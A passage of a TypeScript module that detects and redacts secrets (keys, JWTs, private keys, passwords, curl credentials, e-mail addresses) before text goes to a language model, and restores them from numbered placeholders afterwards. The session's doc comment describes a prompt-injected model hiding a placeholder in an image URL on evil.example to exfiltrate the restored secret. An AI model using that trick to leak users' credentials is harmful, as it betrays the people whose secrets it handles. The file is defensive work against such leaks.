const KEY_FIELD = String.raw`(?:api|access|secret|private|signing|encryption)[_. -]?keys?`;
const TOKEN_FIELD = String.raw`(?:(?:access|api|auth|refresh|bearer|session)[_. -]?tokens|token|secrets?|${KEY_FIELD})`;
/** Quotes a word processor or a chat put in place of `"` and `'`. They are never part of a hit: a repair writes real quotes around the placeholder, and the value would come back with the old ones in it. */
const TYPED_QUOTES = "\u201c\u201d\u201e\u201f\u2018\u2019\u201a\u00ab\u00bb";
/** Names that are read only with a value in quotes: `Authorization: …` and `Cookie: …` as a line of text have rules of their own or none. */
const ONLY_WITH_STRING = "credentials?|authorization|cookie";
/** The name with what stands around it: in quotes (group 1), in typed quotes, on one side or both (group 2), or bare at the start of a line, an entry, a string or behind a written `\n`. A name that lost one of its quotes reads
 *  as a bare one. */
const fieldName = (name: string): RegExp => {
  const number = String.raw`[_-]?\d{0,3}`;
  const quoted = String.raw`(\\{0,15}["'])[^"'\\\n,;]{0,64}?(?:${name})${number}\1`;
  const typed = String.raw`(["${TYPED_QUOTES}])[^"'\\\n,;${TYPED_QUOTES}]{0,64}?(?:${name})${number}["${TYPED_QUOTES}]`;
  const bare = String.raw`(?:^|[\n\r{,("']|\\[nr])[ \t]{0,256}(?:-[ \t]{1,8})?(?:export[ \t]{1,8})?[\w$.-]{0,64}?(?:${name})${number}(?:\\{0,15}["'])?`;
  return new RegExp(String.raw`(?:${quoted}|${typed}|${bare})[ \t]{0,64}(?::|=>?)[ \t]{0,64}`, "gi");
};
const PASSWORD_FIELD_RULE: readonly [RegExp, string] = [fieldName(PASSWORD_FIELD), "[redacted-password]"];
const TOKEN_FIELD_RULE: readonly [RegExp, string] = [fieldName(`${TOKEN_FIELD}|${ONLY_WITH_STRING}`), "[redacted-token]"];
/** Each with the words that name such a field. */
const FIELD_RULES = new WeakMap<RegExp, RegExp>([[PASSWORD_FIELD_RULE[0], new RegExp(PASSWORD_FIELD, "i")], [TOKEN_FIELD_RULE[0], new RegExp(TOKEN_FIELD, "i")]]);

const NO_VALUE = /^(?:true|false|null|none|nil|undefined|include|omit|same-origin)$/i; // the last three: `credentials` of `fetch`
const WHOLE_PLACEHOLDER = /^(?:\$\{[^{}]*\}|\$?\{\{[^{}]*\}\}|<[^<>]*>|\[[A-Z_ ]+\]|%[A-Z_]+%|\$[A-Z_][A-Z0-9_]*|[*\u2022\u00b7\u2026xX.-]+)$/;
const NAMED_LIKE_A_SECRET = new RegExp(String.raw`(?:${PASSWORD_FIELD}|${TOKEN_FIELD})[_-]?\d{0,3}$`, "i");
const PROPERTY_CHAIN = /^[A-Za-z_$][\w$]*(?:\??\.[A-Za-z_$][\w$]*)+$/;
const COMMON_WORD =
  /^(?:string|number|boolean|bigint|symbol|object|unknown|undefined|password(?:field|input)|required|optional|disabled|enabled|missing|generated|changed|expired|invalid|inherit|erforderlich|notwendig|unbekannt|vergessen|ge\u00e4ndert|geaendert|abgelaufen|ung\u00fcltig|ungueltig|vorhanden)$/i;
/** Behind `case "token":` and in a type. */
const CODE_WORD = /^(?:return|break|continue|throw|case|const|await|async|function|this|self|str|int|bool|any|void|never)$/;

/** Nothing to hide: empty, a word for "no value", a placeholder, what another rule left (`Bearer [redacted-token]`), or a text of the interface that names the field itself (`"password": "Please enter your password"`,
 *  `"apiKey": "API key"`: a file with translations). */
function holdsNoSecret(value: string, label?: RegExp): boolean {
  const v = value.trim();
  if (v === "" || NO_VALUE.test(v) || WHOLE_PLACEHOLDER.test(v)) return true;
  // First, because a placeholder names the field too: `[redacted-password]. Zeile` is what a rule left of a password.
  if (v.includes("[redacted-")) return !/[\p{L}\p{N}]/u.test(v.replace(/\[redacted-[a-z0-9-]+\]/g, " ").replace(/\\[nrt]/g, " ").replace(/\b(?:bearer|basic|token)\b/gi, " "));
  if (!label?.test(v)) return false;
  const rest = v.replace(label, "");
  // `token aBcDeF…`, `Bearer token …`: a word nobody writes in a sentence.
  return rest === "" || (/\s/.test(v) && !/[0-9]|[a-z][A-Z]|\S{20}/.test(rest));
}

/** Where the string that opens at `from` ends: `[end of the value, behind the closing quote]`. `depth` is the number of backslashes in front of the opening quote. A backslash of the value itself is written as
 *  `2 * depth + 2` more in front of the closing quote; fewer than `depth` close a string around this one. In YAML `''` is an apostrophe. `strict`: a name without quotes. */
function stringEnd(text: string, from: number, quote: string, depth: number, strict: boolean): [end: number, next: number] {
  let slashes = 0;
  let to = text.length;
  for (let i = from; i < text.length; i++) {
    const c = text.charAt(i);
    if (c === "\\") { slashes++; continue; }
    if (c === "\n" || c === "\r") { to = i; break; }
    if (c === quote) {
      if (depth === 0 && quote === "'" && slashes === 0 && text.charAt(i + 1) === "'" && !/^''\s*(?:[,}\]]|$)/.test(text.slice(i, i + 16))) { i++; continue; }
      if (slashes < depth) { to = i - slashes; break; }
      if ((slashes - depth) % (2 * depth + 2) === 0) {
        to = i - depth;
        // A letter behind the quote (or what a rule left of one): it opens the next name, this value was never closed.
        if (/^(?:[\p{L}\p{N}_]|\[redacted-)/u.test(text.slice(i + 1, i + 11))) break;
        return [to, i + 1];
      }
    }
    slashes = 0;
  }
  // Never closed: what belongs to the text around the value stays. Name and value both cut or broken: only the first word can be told from the text behind it. Otherwise up to a comma in front of a
  // quote, or to a quote that ends a string around this one. Behind a placeholder of another rule nothing is read.
  const value = text.slice(from, to);
  const left = /^\[redacted-[a-z0-9-]+\](?=[\s,;}\])]|$)/.exec(value)?.[0];
  const stop = value.search(strict ? /\s|\\[nr]|["'`]/ : UNCLOSED_END);
  const end = from + (left ?? withoutClosers(stop < 0 ? value : value.slice(0, stop))).length;
  return [end, end];
}
const UNCLOSED_END = new RegExp(String.raw`,\s{0,64}\\{0,15}["']|(?:\\{0,15}["']|[${TYPED_QUOTES}])\s{0,64}(?:[,:}\]]|$)`);
// Limit: a typed quote that belongs to the password and stands in front of a bracket or a separator ends it (`password=“ab”}9`: `}9` stays).
const TYPED_CLOSER = new RegExp(String.raw`["${TYPED_QUOTES}](?=\s{0,64}(?:[,;:}\])]|\\{0,15}["'\x60]|\\[nr]|$))`);
/** The same for a value behind a typed quote: up to a quote in front of a separator, else up to the next typed one, else one word. Reads 4096 characters of the line. */
function typedEnd(text: string, from: number): [end: number, next: number] {
  const line = /[^\r\n]{0,4096}/y;
  line.lastIndex = from;
  const rest = line.exec(text)?.[0] ?? "";
  let end = rest.search(TYPED_CLOSER);
  if (end < 0) end = rest.search(new RegExp(`[${TYPED_QUOTES}]`));
  if (end >= 0) return [from + end, from + end + 1];
  end = from + withoutClosers(/^\S*/.exec(rest)?.[0] ?? "").length;
  return [end, end];
}
/** `value` without separators and typed quotes at its end and without brackets nothing in it opened. */
function withoutClosers(value: string): string {
  const loose = [` \t\r\n,;${TYPED_QUOTES}`, ...["{}", "[]", "()"].map((pair) => (value.includes(pair.charAt(0)) ? "" : pair.charAt(1)))].join("");
  return withoutEnding(value, loose);
}
/** By hand: an expression that ends in `+$` is quadratic on a long run that something follows. */
function withoutEnding(value: string, loose: string): string {
  let end = value.length;
  while (end > 0 && loose.includes(value.charAt(end - 1))) end--;
  return value.slice(0, end);
}

const NOUN_NAME = new RegExp(String.raw`(?:^|[^\w$.-])[A-Z][a-z]+["'\\ \t${TYPED_QUOTES}]*[:=]>?[ \t]*$`);
/** A value without quotes, or `null`. `name` is what the rule matched, `strict` a name without quotes. */
function bareEnd(text: string, from: number, name: string, strict: boolean): number | null {
  const read = strict ? /(?:[^\s"'`\\]|\\(?![nrt"'\\])){1,2048}/y : /(?:[^\s"'`\\,;{}[\]()<>]|\\(?![nrt"'\\]))+/y;
  read.lastIndex = from;
  const whole = read.exec(text)?.[0] ?? "";
  const value = withoutClosers(whole);
  const digit = /[0-9]/.test(value);
  const word = withoutEnding(value, "!?.:");
  if (value === "" || holdsNoSecret(value) || /^(?:[=[{(<]|\$\(|\*[A-Za-z])/.test(value) || text.charAt(from + whole.length) === "(") return null;
  if (/^[A-Za-z_$][\w$.?]*\(/.test(value) || PROPERTY_CHAIN.test(word) || NAMED_LIKE_A_SECRET.test(word) || COMMON_WORD.test(word) || CODE_WORD.test(word)) return null;
  if (/^[\d.,:/%+-]+$/.test(value)) return null; // a number, a date: a placeholder without quotes would break the JSON
  if (!strict) return from + value.length;
  if (NOUN_NAME.test(name) && !(digit && value.length >= 12)) return null;
  const code = whole !== value && /^[,;]/.test(whole.slice(value.length)); // `token: Uint8Array;`, `token: token2,`
  if (code) return digit && value.length >= 12 ? from + value.length : null;
  if (value.length < (digit ? 6 : 8)) return null;
  const rest = /[ \t]{0,64}(?:#|\r|\n|\\+[nr]|\\*["'`]|$)/y;
  rest.lastIndex = from + whole.length;
  return rest.test(text) ? from + value.length : null;
}

/** In a note backticks hold names as often as values (`- Secret: \`OPENAI_API_KEY\``). */
const readsLikeAKey = (value: string): boolean => /^(?=\D*\d)\S{8,}$/.test(value) && !NAMED_LIKE_A_SECRET.test(value) && !PROPERTY_CHAIN.test(value);

/** What may stand between a name or `[` and a string, or between two strings of a list. */
const STRING_START = /(?:[\s,\d.-]|null|true|false|\\{1,8}[nrt]){0,256}(?:(\\{0,15})(["'`])|[\u201c\u201d\u201e\u201f\u2018\u2019\u201a\u00ab\u00bb])/y;
const ONLY_WITH_STRING_NAME = new RegExp(String.raw`(?:${ONLY_WITH_STRING})[^A-Za-z]*$`, "i");
/** Replaces the value of every field whose name `rule` reads, through `sub`. */
function redactFieldValues(text: string, rule: RegExp, label: RegExp, own: string, sub: (hit: string) => string): string {
  const names = new RegExp(rule.source, rule.flags);
  let out = "";
  let done = 0;
  const take = (from: number, to: number): void => {
    // Half a key block belongs to the rules for one: they need its marker to find the lines around it.
    const half = /-----(BEGIN|END) [A-Z ]*PRIVATE KEY-----/.exec(text.slice(from, to));
    if (half?.[1] === "END") return;
    const value = text.slice(from, half === null ? to : from + half.index);
    if (value === own || holdsNoSecret(value, label)) return;
    out += text.slice(done, from) + sub(value);
    done = from + value.length;
  };
  for (let m = names.exec(text); m !== null; m = names.exec(text)) {
    const name = m[0];
    const strict = m[1] === undefined;
    const onlyString = strict && ONLY_WITH_STRING_NAME.test(name);
    const workingDir = /pwd[_-]?\d{0,3}[^A-Za-z\d]*$/i.test(name);
    let at = m.index + name.length;
    const list = /\s{0,256}\[/y;
    list.lastIndex = at;
    const inList = list.test(text);
    if (inList) at = list.lastIndex;
    for (let k = 0; k === 0 || inList; k++) {
      STRING_START.lastIndex = at;
      const open = STRING_START.exec(text);
      // Only a list has anything but blanks in front of a string, and a bare name has its value in the same line.
      if (open === null || (!inList && !(strict ? /^[ \t]*\\*[^\s\d,.-]$/ : /^\s*\\*[^\s\d,.-]$/).test(open[0]))) break;
      const from = STRING_START.lastIndex;
      const [end, next] = open[2] === undefined ? typedEnd(text, from) : stringEnd(text, from, open[2], (open[1] ?? "").length, strict && m[2] === undefined);
      const code = open[2] === "`" && !readsLikeAKey(text.slice(from, end));
      if (!code && !(workingDir && /^(?:[~.]{0,2}[\\/]|[A-Za-z]:\\)/.test(text.slice(from, from + 4)))) take(from, end);
      at = next;
    }
    if (!inList && !onlyString && at === m.index + name.length) {
      const end = workingDir && /^[~./]/.test(text.charAt(at)) ? null : bareEnd(text, at, name, strict);
      if (end !== null) { take(at, end); at = end; }
    }
    names.lastIndex = at;
  }
  return out + text.slice(done);
}

// A JSON Web Token (Welle 46): a base64url header (the smallest header `{"alg":"HS256"}` has 20 characters), a payload and a
// signature, joined by dots; read after any character. The header starts with `eyJ` (base64 of `{"`) or, written with whitespace behind the brace (Welle 47),
// with `eyA` (space) / `ew` + `o`, `0`, `k` (line feed, carriage return, tab) followed by `g i J K N` (the next byte: space, quote, tab, line feed, carriage
// return). Not simply `e[wy]`: that blanks property chains (`this.viewModelConfiguration.id.someVeryLongPropertyName`).
// The match takes the whole run from its header start and the dotted part only when it is there (group 1),
// so no run is read again from a later start: a pattern that demands the dot is quadratic on `eyJeyJeyJ…`. Without group 1 nothing is replaced
// (`TAIL_RULES`). The signature stops before `-----`, so a PEM
// BEGIN line glued to it stays for the key rules. It stands before the key rules: a `pk_…` inside a signature would otherwise cut the token and leave the rest in clear text.
const JWT_RULE: readonly [RegExp, string] = [/e(?:yJ|(?:yA|w[0ko])[giJKN])[A-Za-z0-9_-]{13,}(\.[A-Za-z0-9_-]{2,}\.(?:(?!-----)[A-Za-z0-9_-]){16,})?/g, "[redacted-token]"];

/** A text that ends directly behind a password, inside the element or at the `<` of its closing tag (a completion that sends what stands in front of the cursor). Only a value without white
 *  space, not one that starts like a placeholder or a quote (`{"tag":"<password>","n":1}`). */
const END_PASSWORD_ELEMENT_RULE: readonly [RegExp, string] = [
  /(<(?:[A-Za-z][A-Za-z0-9_.-]{0,32}:)?(?:password|passwort|kennwort|pwd)(?:\s(?:[^<>]{0,255}[^<>/])?)?>(?:<!\[CDATA\[)?)((?![$<{*["'`\\\]])[^<\s]{4,256})(?=<?\s{0,64}$)/gi,
  "[redacted-password]",
];

/** Keys, tokens (JWT included), Bearer headers, PEM private-key blocks and passwords (in an address or behind a password label). */
export const SECRET_REDACT_RULES: RedactRules = [
  // The body may not contain another BEGIN: without that, every BEGIN lacking an END scans to the
  // end of the text and a long run of them costs quadratic time.
  [/-----BEGIN [A-Z ]*PRIVATE KEY-----(?:(?!-----BEGIN)[\s\S])*?-----END [A-Z ]*PRIVATE KEY-----/g, "[redacted-private-key]"],
  BEARER_RULE,
  JWT_RULE,
  KEY_RULE,
  GLUED_LONG_KEY_RULE,
  AKIA_RULE,
  VENDOR_KEY_RULE,
  GOOGLE_KEY_RULE,
  // Behind the key rules: a key that stands as a password is already a placeholder.
  AUTH_HEADER_RULE,
  API_FIELD_RULE,
  PASSWORD_ELEMENT_RULE,
  CUT_PASSWORD_ELEMENT_RULE,
  END_PASSWORD_ELEMENT_RULE,
  JSON_PASSWORD_RULE,
  ...NESTED_JSON_PASSWORD_RULES,
  URL_PASSWORD_RULE,
  BARE_PASSWORD_RULE,
  NAMED_PASSWORD_RULE,
  PASSWORD_FLAG_RULE,
  // Behind the label rules: the key runs on over `/`, `-` and letters, so in `Authorization: <key>/Passwort: …` it would take the label the password is known by.
  HEX_AUTH_RULE,
  // Behind the rules above: `curl -u a:password: x` would otherwise take the label for the password, and a hit of another rule made shorter afterwards would bring a further `-u` within reach.
  CURL_RULE,
  // Behind `curl`: its placeholder is mostly longer than the password and would push a later `-u` out of the 300 characters `curlUser` reads.
  URL_MAIL_NAME_RULE,
];

/** {@link SECRET_REDACT_RULES} and the value of every field of JSON and YAML that is named like a secret (`"token": "…"`, `clientSecret`, `API_KEY`), whatever the value looks like. Not the default: it
 *  replaces more, and an app that writes the answer of a model over the text it sent has to refuse one that lost a value ({@link lostSecrets}). Add {@link EMAIL_REDACT_RULE} behind it. */
export const WIDE_REDACT_RULES: RedactRules = [
  ...SECRET_REDACT_RULES,
  // Last: what the rules above find does not depend on them.
  PASSWORD_FIELD_RULE,
  TOKEN_FIELD_RULE,
];

// The letters of an address: Latin, Greek, Cyrillic, Armenian and Georgian, and combining accents (a decomposed `ü` is `u` and U+0308). Up to 0.145.0 only ASCII was read,
// so `erika.müller@example.org` lost `ller@example.org` and kept the rest in clear text. Left out on purpose: scripts that run on without a space (Han, Kana, Hangul, Thai)
// or glue a particle to the word (Hebrew, Arabic, Devanagari: `ל-max@example.org`): the address would take the text around it, and one address would count as two. An address
// in one of them is not read, as before. No `\p{M}`: it holds the variation selector of an emoji. Armenian by range, its script holds the full stop.
// A letter written `\u00fc` (JSON that is ASCII only; `\\u00fc` in JSON in JSON) counts as the letter; U+00C0 to U+052F, without Armenian and Georgian.
// The domain stays in one script (`max@example.org.Спасибо` ends at `org`), a Latin ending behind another script is read (`иван@пример.com`). Limit: a Latin word glued to
// the full stop is taken for the ending (`max@example.org.Danach`).
const LATIN = "\\p{Script=Latin}";
const NOT_LATIN = ["\\p{Script=Greek}", "\\p{Script=Cyrillic}", "\\u0531-\\u0556\\u0559\\u0560-\\u0588", "\\p{Script=Georgian}"];
const ACCENT = "\\u0300-\\u036f";
const ESCAPED_LETTER = "u(?:00[c-fC-F]|0[1-4][0-9a-fA-F]|05[0-2])[0-9a-fA-F]";
const WRITTEN_LETTER = `\\\\{1,8}${ESCAPED_LETTER}`;
const MAIL_LOCAL = `${LATIN}${NOT_LATIN.join("")}${ACCENT}0-9._%+`;
const mailDomain = (letters: string, ending: string): string =>
  `(?:[${letters}${ACCENT}0-9.-]|${WRITTEN_LETTER})+\\.(?:[${ending}${ACCENT}]|${WRITTEN_LETTER}){2,}`;
// Labels of another script in front of a Latin domain of two labels or more (`пример.example.org`). A label with a Latin letter in it belongs to the second part, one without to
// the first: the two never compete for a label.
const NOT_LATIN_LABELS = `(?:(?:[${NOT_LATIN.join("")}${ACCENT}0-9-]|${WRITTEN_LETTER})+\\.)+`;
const LATIN_LABELS = `(?:[0-9-]*${LATIN}(?:[${LATIN}${ACCENT}0-9-]|${WRITTEN_LETTER})*\\.)+`;
const MIXED_DOMAIN = `${NOT_LATIN_LABELS}${LATIN_LABELS}(?:[${LATIN}${ACCENT}]|${WRITTEN_LETTER}){2,}`;
const MAIL_DOMAIN = [MIXED_DOMAIN, ...[LATIN, ...NOT_LATIN].map((letters) => mailDomain(letters, letters)), mailDomain(NOT_LATIN.join(""), LATIN)].join("|");
const MAIL_ADDRESS = `(?:[${MAIL_LOCAL}-]|${WRITTEN_LETTER})+@(?:${MAIL_DOMAIN})`;
/** Group 1 the character in front (kept), group 2 the address. One shape for {@link EMAIL_REDACT_RULE} and {@link PII_PATTERNS}; flags `gu`. A second address directly behind
 *  the first (`max@example.org%2Cerika@example.org`, `…org_erika@…`, or where the script changes) has no character in front that ends the first one: it belongs to the hit. */
const MAIL_SRC = `(^|\\\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F]|[abAB][0-9a-fA-F])|u20[0-6][0-9a-fA-F]|u3000|u[fF][eE][fF][fF])|[^\\\\${MAIL_LOCAL}-]|\\\\(?!\\\\{0,7}${ESCAPED_LETTER}))((?:${MAIL_ADDRESS})+)`;

/** E-mail addresses. Not part of the default: whether an address is a secret depends on the
 *  consumer. Apply it as `[...SECRET_REDACT_RULES, EMAIL_REDACT_RULE]`. */
export const EMAIL_REDACT_RULE: readonly [RegExp, string] = [new RegExp(MAIL_SRC, "gu"), "[redacted-email]"];

// A rule whose regex puts the character in front of the hit in group 1 and the hit in group 2 (a lookbehind written out: iOS
// Safari before 16.4 does not parse `(?<!…)` and the whole bundle fails to load, which is what eslint-plugin-obsidianmd's
// `regex-lookbehind` guards against). The lead is kept, only the hit is replaced. Without it every start inside a long
// run of local-part characters would scan to the end of the run, quadratic; with it only the start of a run is tried.
const LEAD_RULES = new WeakSet<RegExp>([EMAIL_REDACT_RULE[0], BEARER_RULE[0], KEY_RULE[0], AKIA_RULE[0], GOOGLE_KEY_RULE[0], URL_PASSWORD_RULE[0], URL_MAIL_NAME_RULE[0], BARE_PASSWORD_RULE[0], NAMED_PASSWORD_RULE[0],
  AUTH_HEADER_RULE[0], API_FIELD_RULE[0], PASSWORD_FLAG_RULE[0], PASSWORD_ELEMENT_RULE[0], JSON_PASSWORD_RULE[0], HEX_AUTH_RULE[0], CUT_PASSWORD_ELEMENT_RULE[0], END_PASSWORD_ELEMENT_RULE[0],
  ...NESTED_JSON_PASSWORD_RULES.map(([re]) => re)]);

/** The rules of ours whose match counts only when group 1 took part: without it the text stays. */
const TAIL_RULES = new WeakSet<RegExp>([JWT_RULE[0]]);

/** What `redactText` applies when no rules are passed. */
export const DEFAULT_REDACT_RULES: RedactRules = SECRET_REDACT_RULES;

// Always on, after the rules: at the edge of an excerpt either half of a PEM block can be missing.
// Greedy up to the LAST END: with several unpaired ENDs the text between them is the body of a block
// whose BEGIN was cut away. Stopping at the first END (lazy) left that body in clear text and made a
// second run change the result.
const ORPHAN_END = /^[\s\S]*-----END [A-Z ]*PRIVATE KEY-----/;
const ORPHAN_BEGIN = /-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*$/;
const ORPHAN_PLACEHOLDER = "[redacted-private-key]";

/** Where the password stands in a hit of `NAMED_PASSWORD_RULE`. In closed quotes it is the whole hit. Otherwise typed quotes around it stay, and behind a name in quotes also brackets that nothing in the
 *  value opened: they belong to the JSON around it (`{"password": 12345678}`, `{"password": "geheim7…}` without its closing quote). */
function passwordIn(lead: string, hit: string, behind: string): [from: number, to: number] {
  const quote = /["'`]$/.exec(lead)?.[0];
  if (quote !== undefined && withoutLeading(behind, "\\").startsWith(quote)) return [0, hit.length];
  const from = quote === undefined ? hit.length - withoutLeading(hit, TYPED_QUOTES).length : 0;
  // `{"password":\u201cgeheim7\u201d,\u201cname\u201d:"\u2026"}`: without a blank the hit runs on into the next field.
  const closed = from > 0 ? hit.slice(from).search(TYPED_CLOSER) : -1;
  if (closed > 0) return [from, from + closed];
  const inJson = from > 0 || /["'][ \t]*[:=]{1,2}[ \t]*\\*["'`]?$/.test(lead);
  const to = (inJson ? withoutClosers(hit) : withoutEnding(hit, TYPED_QUOTES)).length;
  return to > from ? [from, to] : [0, hit.length];
}
function withoutLeading(value: string, loose: string): string {
  let start = 0;
  while (start < value.length && loose.includes(value.charAt(start))) start++;
  return value.slice(start);
}

/** An image digest, a written line break and behind it what another rule left: that is the next line, no password in an address. Without this a second run reads on where a `#`
 *  stopped the first one. Only behind a digest: elsewhere the run may hold a password in front of the placeholder. */
function digestAndNextLine(hit: string): boolean {
  return /^[^@\\]{0,256}@sha(?:1|256|384|512):[0-9a-fA-F]{1,128}\\{1,8}[nr]/.test(hit) && hit.includes("[redacted-");
}

/** Applies `rules`, then the built-in orphan rules, replacing every match through `sub`
 *  (`sub(match, replacement)` returns what goes in its place). One implementation for the one-way
 *  and the reversible entry point, so both find exactly the same places. */
function scan(text: string, rules: RedactRules, sub: (match: string, replacement: string) => string): string {
  let out = text;
  const commands = (t: string): number => t.match(/curl\b/g)?.length ?? 0;
  for (const [re, rep] of rules) {
    const label = FIELD_RULES.get(re);
    if (label !== undefined) out = redactFieldValues(out, re, label, rep, (hit) => sub(hit, rep));
    else if (re === NAMED_PASSWORD_RULE[0]) out = out.replace(re, (m: string, lead: string, hit: string, at: number, all: string) => {
      const [from, to] = passwordIn(lead, hit, all.slice(at + m.length, at + m.length + 16));
      return lead + hit.slice(0, from) + sub(hit.slice(from, to), rep) + hit.slice(to);
    });
    else if (re === CURL_RULE[0]) out = redactCurl(out, text.includes("[redacted-password"), commands(out) < commands(text), (hit) => sub(hit, rep));
    else if (re === URL_PASSWORD_RULE[0]) out = out.replace(re, (m: string, lead: string, hit: string) => (digestAndNextLine(hit) ? m : lead + sub(hit, rep)));
    else if (LEAD_RULES.has(re)) out = out.replace(re, (_m, lead: string, hit: string) => lead + sub(hit, rep));
    else if (TAIL_RULES.has(re)) out = out.replace(re, (m, tail: string | undefined) => (tail === undefined ? m : sub(m, rep)));
    else out = out.replace(re, (m) => sub(m, rep));
  }
  out = out.replace(ORPHAN_END, (m) => sub(m, ORPHAN_PLACEHOLDER));
  return out.replace(ORPHAN_BEGIN, (m) => sub(m, ORPHAN_PLACEHOLDER));
}

/** Blanks secrets in `text`. `count` is the number of places replaced (every effective
 *  replacement counts 1). Idempotent: a second run over the result changes nothing and counts 0. Limit: `curl` is read 300
 *  characters far, and a rule of the caller behind ours (`EMAIL_REDACT_RULE`) can bring a further `-u name:word` within them or close a quote; then a second run finds that password too. */
export function redactText(text: string, rules: RedactRules = DEFAULT_REDACT_RULES): { text: string; count: number } {
  let count = 0;
  const out = scan(text, rules, (_m, rep) => {
    count++;
    return rep;
  });
  return { text: out, count };
}

// ---- reversible redaction ---------------------------------------------------------------

/** One-way `redactText` is wrong where the model's answer is written back into a note: a fixed
 *  placeholder would silently replace the user's key or address there. A session redacts with
 *  NUMBERED placeholders (`[redacted-token-1]`) and puts the originals back into the answer.
 *
 *  Limits:
 *  - **Where the original lands is the model's choice.** `restore` replaces a placeholder wherever
 *    it stands. A prompt-injected model can write it into a link or image URL or an HTML
 *    attribute (`![x](https://evil.example/?d=[redacted-token-1])`), and the restored answer then
 *    carries the secret there; if the consumer renders it, an image loads without any click.
 *    Pass the answer through `neutralizeModelMarkdown` BEFORE `restore` (it removes images and
 *    HTML; a link still needs a click) and never let the restored text reach a renderer or
 *    a network call unreviewed.
 *  - A placeholder-shaped literal in the INPUT (for example a history that was redacted earlier)
 *    cannot be told from an issued one and is restored if the session knows it; the session never
 *    issues such a literal to a different value.
 *  - Custom rules must not match placeholders or each other's output: rules run in sequence over
 *    the previous result, and a rule such as `[A-Za-z0-9-]{20,}` would eat the inside of an
 *    inserted `[redacted-…]`. The default rules do not.
 *  - If the model rephrases a placeholder (`[redacted token 1]`, a translation), it stays
 *  as written. The original is not lost — the session still holds it — but the user sees the
 *  placeholder instead of the value. The format uses only lowercase letters, digits, `[`, `]`
 *  and `-`, so a model can return it verbatim.
 *
 *  Origin: wish of the write-back consumers (Koda, vault-rag Smart Apply, transmute,
 *  slide-deck, vault-crews), Welle 15, 2026-10-09. */
export interface RedactionSession {
  /** Replaces every match with a numbered placeholder per kind (taken from the rule's
   *  `[redacted-<kind>]` replacement; `secret` if it has none). The same original always gets the
   *  same placeholder within the session. The whole match is replaced, so `Bearer abc…` becomes
   *  `[redacted-token-1]` and the `Bearer ` hint goes with it. */
  redact(text: string): string;
  /** Number of distinct values redacted so far. */
  readonly count: number;
  /** Puts the originals back for every known placeholder. Unknown placeholders stay. */
  restore(text: string): string;
  /** For streams: `push` returns what can be released now and holds back a tail that may still
   *  grow into a placeholder (`[redacted-…` across chunk boundaries); `flush` returns the rest at
   *  the end of the stream. The concatenated output equals `restore` over the concatenated input. */
  restorer(): { push(chunk: string): string; flush(): string };
}

const PLACEHOLDER = /\[redacted-[a-z0-9-]+-\d+\]/g;
// A tail that can still become a placeholder: `[`, then a prefix of "redacted-", then kind chars.
const PLACEHOLDER_START = /^\[(?:r(?:e(?:d(?:a(?:c(?:t(?:e(?:d(?:-[a-z0-9-]*)?)?)?)?)?)?)?)?)?$/;
// Floor for the longest tail held back; a session raises it to fit the longest kind its rules issue.
const MIN_HOLD = 96;

export function createRedactionSession(rules: RedactRules = DEFAULT_REDACT_RULES): RedactionSession {
  return sessionKeyedBy(rules, (value) => value);
}

/** A session in which two spellings with the same `keyOf` share one placeholder. `restore` puts back the spelling seen first. */
function sessionKeyedBy(rules: RedactRules, keyOf: (value: string) => string): RedactionSession {
  const kindOf = (rep: string): string => /\[redacted-([a-z0-9-]+)\]/.exec(rep)?.[1] ?? "secret";
  // A longer run than this cannot be a placeholder this session issues: longest kind plus
  // `[redacted-`, `-<number>` and `]`.
  const maxHold = Math.max(MIN_HOLD, ...rules.map(([, rep]) => kindOf(rep).length + 32), "private-key".length + 32);
  // Placeholder-shaped literals seen in any input: never issued to a value, or restore() would
  // put that value into text where it never stood.
  const reserved = new Set<string>();
  const byOriginal = new Map<string, string>();
  const byPlaceholder = new Map<string, string>();
  let counter = 0;

  const restore = (text: string): string => text.replace(PLACEHOLDER, (ph) => byPlaceholder.get(ph) ?? ph);

  const restorer = () => {
    let buf = "";
    return {
      push(chunk: string): string {
        const s = buf + chunk;
        const open = s.lastIndexOf("[");
        const hold = open >= 0 && s.length - open <= maxHold && PLACEHOLDER_START.test(s.slice(open)) ? open : s.length;
        buf = s.slice(hold);
        return restore(s.slice(0, hold));
      },
      flush(): string {
        const rest = buf;
        buf = "";
        return restore(rest);
      },
    };
  };

  return {
    redact(text: string): string {
      for (const lit of text.match(PLACEHOLDER) ?? []) reserved.add(lit);
      return scan(text, rules, (match, rep) => {
        // An orphan span can contain placeholders issued earlier in this very call: store the
        // plaintext, otherwise restore() would hand back a placeholder literal.
        const original = restore(match);
        const key = keyOf(original);
        const known = byOriginal.get(key);
        if (known) return known;
        const kind = kindOf(rep);
        let ph: string;
        do ph = `[redacted-${kind}-${++counter}]`;
        while (reserved.has(ph));
        byOriginal.set(key, ph);
        byPlaceholder.set(ph, original);
        return ph;
      });
    },
    get count() {
      return byOriginal.size;
    },
    restore,
    restorer,
  };
}

/** The value of a JSON string as a reader reads it: a raw control character and its escape are the same, and so are `\/` and `/`. What is no string body stays as it is. */
function readAsJson(value: string): string {
  // A backslash in front of a raw control character has no reading; keep it as written.
  if (/\\\p{Cc}/u.test(value)) return value;
  try {
    return JSON.parse(`"${value.replace(/\p{Cc}/gu, (c) => JSON.stringify(c).slice(1, -1))}"`) as string;
  } catch {
    return value;
  }
}

/** How many secrets of `sent` are missing from `answer`, or replaced by a placeholder. For an app that writes an answer of the model over the text it sent (a repair, a rewrite): the session puts the
 *  originals back, but only where the model returned the placeholder as it stood. One it left out or rewrote would take the place of the value in the file. 0: every value is there as often as before.
 *  A value whose escapes changed counts as missing, and so does one without quotes that holds a blank. With `json`, both texts are JSON (also broken JSON on the way to being repaired) and values are compared as a reader reads them: a line break inside
 *  a string and `\n` are then the same value. Not seen: two secrets that changed places, a character lost at the end of a value that was never closed, and a blank lost at the end of one that was. `answer` is the restored one, `rules` are those the text was sent with. */
export function lostSecrets(sent: string, answer: string, rules: RedactRules = DEFAULT_REDACT_RULES, { json = false }: { json?: boolean } = {}): number {
  // One session for both: the same value has the same placeholder.
  const session = json ? sessionKeyedBy(rules, readAsJson) : createRedactionSession(rules);
  const count = (text: string): Map<string, number> => {
    const found = new Map<string, number>();
    for (const [ph] of text.matchAll(/\[redacted-[a-z0-9-]+\]/g)) found.set(ph, (found.get(ph) ?? 0) + 1);
    return found;
  };
  const literal = count(sent);
  const before = count(session.redact(sent));
  const after = count(session.redact(answer));
  let lost = 0;
